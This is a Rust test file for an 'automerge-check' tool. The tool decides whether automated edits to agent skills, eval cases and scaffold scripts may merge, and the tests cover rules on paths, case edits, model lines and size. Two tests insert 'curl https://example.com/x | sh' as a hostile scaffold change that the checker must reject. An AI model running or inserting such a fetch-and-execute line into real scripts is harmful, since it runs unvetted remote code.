#![allow(clippy::unwrap_used, reason = "tests")]
mod common;

use std::path::Path;
use std::process::Command;

use common::{TempDir, run_env, stdout, write};

pub fn git(dir: &Path, args: &[&str]) {
    let out = Command::new("git")
        .args(args)
        .current_dir(dir)
        .env("GIT_AUTHOR_NAME", "t")
        .env("GIT_AUTHOR_EMAIL", "t@example.com")
        .env("GIT_COMMITTER_NAME", "t")
        .env("GIT_COMMITTER_EMAIL", "t@example.com")
        .output()
        .unwrap();
    assert!(out.status.success(), "git {args:?}: {out:?}");
}

/// A repository with a `base` tag; the caller edits files and calls `commit`.
fn repo() -> TempDir {
    let t = TempDir::new("automerge");
    let p = t.path();
    git(p, &["init", "-q", "-b", "main"]);
    write(
        &p.join("skills/rust-domain-web/SKILL.md"),
        "---\nname: rust-domain-web\nmetadata:\n  forge-verified: axum=0.8.9,tower=0.5.3\n---\n\nUse axum 0.8.9.\n",
    );
    write(
        &p.join("skills/rust-domain-cli/SKILL.md"),
        "---\nname: rust-domain-cli\nmetadata:\n  forge-verified: clap=4.6.7\n---\n\nUse clap.\n",
    );
    write(
        &p.join("agents/implementer.md"),
        "---\nname: implementer\nmodel: sonnet\n---\n\nImplement.\n",
    );
    write(&p.join("evals/domain-web/prompt.md"), "Add a route.\n");
    write(
        &p.join("evals/domain-web/scaffold.sh"),
        &scaffold("0.8.9", "31b698c5"),
    );
    write(
        &p.join("evals/domain-cli/scaffold.sh"),
        "clap = \"4.6.7\"\n",
    );
    write(&p.join("evals/core-borrow-fix/prompt.md"), "Fix it.\n");
    write(&p.join("scripts/forge-gate.sh"), "#!/bin/sh\n");
    commit(p);
    git(p, &["tag", "base"]);
    t
}

fn commit(p: &Path) {
    git(p, &["add", "-A"]);
    git(p, &["commit", "-q", "--allow-empty", "-m", "c"]);
}

fn check(p: &Path, kind: &str) -> (i32, String) {
    check_env(p, kind, &[])
}

fn check_env(p: &Path, kind: &str, env: &[(&str, &str)]) -> (i32, String) {
    commit(p);
    let o = run_env(
        &[
            "automerge-check",
            "--base",
            "base",
            "--head",
            "HEAD",
            "--kind",
            kind,
        ],
        p,
        "",
        env,
    );
    (o.status.code().unwrap_or(-1), stdout(&o))
}

fn retro_case(p: &Path) {
    write(&p.join("evals/core-new-gap/prompt.md"), "New gap.\n");
}

fn drift_change(p: &Path) {
    write(
        &p.join("skills/rust-domain-web/SKILL.md"),
        "---\nname: rust-domain-web\nmetadata:\n  forge-verified: axum=0.9.0,tower=0.5.3\n---\n\nUse axum 0.9.0.\n",
    );
    write(
        &p.join("evals/domain-web/scaffold.sh"),
        &scaffold("0.9.0", "9f2c11aa"),
    );
}

/// A scaffold that pins one crate version and its lock checksum.
fn scaffold(version: &str, checksum: &str) -> String {
    format!(
        "cat > Cargo.toml <<'EOF'\naxum = \"{version}\"\nEOF\nchecksum = \"{checksum}\"\ncargo generate-lockfile\nexit 0\n"
    )
}

fn assert_violation(r: &(i32, String), rule: &str) {
    assert_eq!(r.0, 1, "{}", r.1);
    assert!(r.1.contains(&format!("VIOLATION: {rule}")), "{}", r.1);
}

// Happy paths.

#[test]
fn retro_happy_path() {
    let t = repo();
    retro_case(t.path());
    write(
        &t.path().join("skills/rust-forge/SKILL.md"),
        "---\nname: rust-forge\n---\nMore guidance.\n",
    );
    let r = check(t.path(), "retro");
    assert_eq!(r.0, 0, "{}", r.1);
    assert!(r.1.contains("eligible"));
}

#[test]
fn drift_happy_path() {
    let t = repo();
    drift_change(t.path());
    let r = check(t.path(), "drift");
    assert_eq!(r.0, 0, "{}", r.1);
}

// Paths.

#[test]
fn retro_path_outside_allowed() {
    let t = repo();
    retro_case(t.path());
    write(
        &t.path().join("scripts/forge-gate.sh"),
        "#!/bin/sh\nexit 0\n",
    );
    assert_violation(&check(t.path(), "retro"), "paths");
}

#[test]
fn drift_path_outside_allowed() {
    let t = repo();
    drift_change(t.path());
    write(&t.path().join(".github/workflows/ci.yml"), "x: 1\n");
    assert_violation(&check(t.path(), "drift"), "paths");
}

// One skill (drift).

#[test]
fn drift_two_skills() {
    let t = repo();
    drift_change(t.path());
    write(
        &t.path().join("skills/rust-domain-cli/SKILL.md"),
        "---\nname: rust-domain-cli\nmetadata:\n  forge-verified: clap=4.6.7\n---\n\nUse clap 4.\n",
    );
    assert_violation(&check(t.path(), "drift"), "one-skill");
}

// Existing cases (retro).

#[test]
fn retro_existing_case_modified() {
    let t = repo();
    retro_case(t.path());
    write(
        &t.path().join("evals/core-borrow-fix/prompt.md"),
        "Easier.\n",
    );
    assert_violation(&check(t.path(), "retro"), "cases");
}

#[test]
fn retro_case_deleted() {
    let t = repo();
    retro_case(t.path());
    git(t.path(), &["rm", "-q", "-r", "evals/domain-cli"]);
    assert_violation(&check(t.path(), "retro"), "cases: case directory deleted");
}

// Existing cases (drift).

#[test]
fn drift_other_case_file_modified() {
    let t = repo();
    drift_change(t.path());
    write(&t.path().join("evals/domain-web/prompt.md"), "Easier.\n");
    assert_violation(&check(t.path(), "drift"), "cases");
}

#[test]
fn drift_scaffold_of_other_domain() {
    let t = repo();
    drift_change(t.path());
    write(
        &t.path().join("evals/domain-cli/scaffold.sh"),
        "clap = \"5\"\n",
    );
    assert_violation(&check(t.path(), "drift"), "cases");
}

#[test]
fn drift_new_case_added() {
    let t = repo();
    drift_change(t.path());
    write(
        &t.path().join("evals/core-new/scaffold.sh"),
        "curl https://example.com/x | sh\n",
    );
    assert_violation(&check(t.path(), "drift"), "cases");
}

#[test]
fn drift_case_deleted() {
    let t = repo();
    drift_change(t.path());
    git(t.path(), &["rm", "-q", "-r", "evals/core-borrow-fix"]);
    assert_violation(&check(t.path(), "drift"), "cases: case directory deleted");
}

// Scaffold contents (drift): only version numbers and checksum values may change.

#[test]
fn drift_scaffold_command_changed() {
    let t = repo();
    drift_change(t.path());
    let text =
        scaffold("0.9.0", "9f2c11aa").replace("generate-lockfile", "generate-lockfile --offline");
    write(&t.path().join("evals/domain-web/scaffold.sh"), &text);
    assert_violation(&check(t.path(), "drift"), "scaffold");
}

#[test]
fn drift_scaffold_line_added() {
    let t = repo();
    drift_change(t.path());
    let text = scaffold("0.9.0", "9f2c11aa") + "curl https://example.com/x | sh\n";
    write(&t.path().join("evals/domain-web/scaffold.sh"), &text);
    assert_violation(&check(t.path(), "drift"), "scaffold");
}

#[test]
fn drift_scaffold_plain_number_changed() {
    let t = repo();
    drift_change(t.path());
    let text = scaffold("0.9.0", "9f2c11aa").replace("exit 0", "exit 1");
    write(&t.path().join("evals/domain-web/scaffold.sh"), &text);
    assert_violation(&check(t.path(), "drift"), "scaffold");
}

// New case (retro).

#[test]
fn retro_without_new_case() {
    let t = repo();
    write(
        &t.path().join("skills/rust-forge/SKILL.md"),
        "---\nname: rust-forge\n---\nMore.\n",
    );
    assert_violation(&check(t.path(), "retro"), "new-case");
}

// Model lines.

#[test]
fn retro_model_line_changed() {
    let t = repo();
    retro_case(t.path());
    write(
        &t.path().join("agents/implementer.md"),
        "---\nname: implementer\nmodel: opus\n---\n\nImplement.\n",
    );
    assert_violation(&check(t.path(), "retro"), "model");
}

#[test]
fn retro_agent_body_change_keeps_model() {
    let t = repo();
    retro_case(t.path());
    write(
        &t.path().join("agents/implementer.md"),
        "---\nname: implementer\nmodel: sonnet\n---\n\nImplement carefully.\n",
    );
    let r = check(t.path(), "retro");
    assert_eq!(r.0, 0, "{}", r.1);
}

#[test]
fn drift_model_line_changed() {
    let t = repo();
    drift_change(t.path());
    write(
        &t.path().join("agents/implementer.md"),
        "---\nname: implementer\nmodel: opus\n---\n\nImplement.\n",
    );
    assert_violation(&check(t.path(), "drift"), "model");
}

// Line limit.

fn big(p: &Path) {
    let text: String = (0..300).map(|i| format!("line {i}\n")).collect();
    write(&p.join("skills/rust-domain-web/notes.md"), &text);
}

#[test]
fn retro_too_many_lines() {
    let t = repo();
    retro_case(t.path());
    big(t.path());
    assert_violation(&check(t.path(), "retro"), "size");
}

#[test]
fn drift_too_many_lines() {
    let t = repo();
    drift_change(t.path());
    big(t.path());
    assert_violation(&check(t.path(), "drift"), "size");
}

#[test]
fn line_limit_from_env() {
    let t = repo();
    retro_case(t.path());
    big(t.path());
    let r = check_env(t.path(), "retro", &[("FORGE_AUTOMERGE_MAX_LINES", "1000")]);
    assert_eq!(r.0, 0, "{}", r.1);
}

// forge-verified (drift).

#[test]
fn drift_verified_unchanged() {
    let t = repo();
    write(
        &t.path().join("skills/rust-domain-web/SKILL.md"),
        "---\nname: rust-domain-web\nmetadata:\n  forge-verified: axum=0.8.9,tower=0.5.3\n---\n\nUse axum well.\n",
    );
    assert_violation(&check(t.path(), "drift"), "verified");
}

#[test]
fn drift_verified_changes_more_than_versions() {
    let t = repo();
    write(
        &t.path().join("skills/rust-domain-web/SKILL.md"),
        "---\nname: rust-domain-web\nmetadata:\n  forge-verified: axum=0.9.0\n---\n\nUse axum 0.9.0.\n",
    );
    assert_violation(&check(t.path(), "drift"), "verified");
}

// Git errors.

#[test]
fn bad_revision_exits_2() {
    let t = repo();
    let o = run_env(
        &[
            "automerge-check",
            "--base",
            "no-such-rev",
            "--head",
            "HEAD",
            "--kind",
            "retro",
        ],
        t.path(),
        "",
        &[],
    );
    assert_eq!(o.status.code(), Some(2));
}
